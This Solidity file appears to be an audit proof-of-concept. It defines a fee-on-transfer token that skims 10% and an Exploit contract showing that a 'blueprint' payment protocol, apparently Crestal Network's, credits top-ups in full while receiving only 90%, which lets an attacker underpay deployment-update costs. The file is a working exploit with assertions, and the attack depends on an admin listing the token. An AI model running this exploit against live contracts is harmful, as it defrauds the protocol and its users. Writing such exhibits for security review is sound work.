// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract FeeToken_9020_L03_r2 {
    string public name = "Fee Token";
    string public symbol = "FEE";
    uint8 public decimals = 18;
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;
    uint256 public totalSupply;

    event Transfer(address indexed from, address indexed to, uint256 value);
    event Approval(address indexed owner, address indexed spender, uint256 value);

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
        totalSupply += amount;
        emit Transfer(address(0), to, amount);
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        emit Approval(msg.sender, spender, amount);
        return true;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        _move(msg.sender, to, amount);
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        uint256 allowed = allowance[from][msg.sender];
        require(allowed >= amount, "allowance");
        allowance[from][msg.sender] = allowed - amount;
        _move(from, to, amount);
        return true;
    }

    function _move(address from, address to, uint256 amount) internal {
        require(balanceOf[from] >= amount, "balance");
        balanceOf[from] -= amount;
        uint256 received = amount * 9 / 10; // 10% fee skimmed
        balanceOf[to] += received;
        totalSupply -= amount - received;
        emit Transfer(from, to, received);
    }
}

contract Exploit_9020_L03_r2 is ExhibitHarness {
    FeeToken_9020_L03_r2 feeToken;
    address attacker = makeAddr("attacker");
    address worker = makeAddr("worker");
    address feeWallet = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);
    bytes32 projId = bytes32(uint256(0xdeadbeef1));
    string prop = "proposal";
    string url = "https://app.crestal.network";

    function _setup() private {
        feeToken = new FeeToken_9020_L03_r2();
        feeToken.mint(attacker, 1_000e18);
        // admin registers the attacker's token as a payment address
        blueprint.addPaymentAddress(address(feeToken));
        blueprint.setUpdateCreateAgentTokenCost(address(feeToken), 100e18);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1); // admin must list the attacker's token as a payment address
        _setup();
        _attacker(attacker);
        _measureToken(address(feeToken));
        _protocol(feeWallet);

        // 1) attacker inflates userTopUpMp credit: requests 100e18, protocol receives only 90e18
        vm.startPrank(attacker);
        feeToken.approve(address(blueprint), type(uint256).max);
        blueprint.userTopUp(address(feeToken), 100e18);
        vm.stopPrank();

        uint256 credited = blueprint.userTopUpMp(attacker, address(feeToken));
        uint256 received = feeToken.balanceOf(feeWallet);
        // Broken invariant: credited balance exceeds funds actually collected
        assertTrue(credited > received, "no accounting inflation");
        assertEq(credited, 100e18, "credit not full amount");
        assertEq(received, 90e18, "fee wallet received full amount?");
        _impact("broken_invariant", 1); // userTopUpMp credit != tokens actually collected

        // 2) consume the underpayment via updateWorkerDeploymentConfig on a real request
        vm.startPrank(attacker);
        bytes32 reqId = blueprint.createAgentWithToken(projId, prop, address(0), url, address(feeToken));
        vm.stopPrank();
        vm.prank(worker);
        blueprint.submitDeploymentRequest(projId, reqId);

        uint256 walletBefore = feeToken.balanceOf(feeWallet);
        vm.prank(attacker);
        blueprint.updateWorkerDeploymentConfig(address(feeToken), projId, reqId, "newConfig");
        uint256 actuallyPaid = feeToken.balanceOf(feeWallet) - walletBefore;

        // update cost is 100e18 but only 90e18 actually reached the protocol
        assertEq(actuallyPaid, 90e18, "protocol charged full cost in real tokens?");
        assertTrue(actuallyPaid < 100e18, "no underpayment via fee-on-transfer token");
    }
}
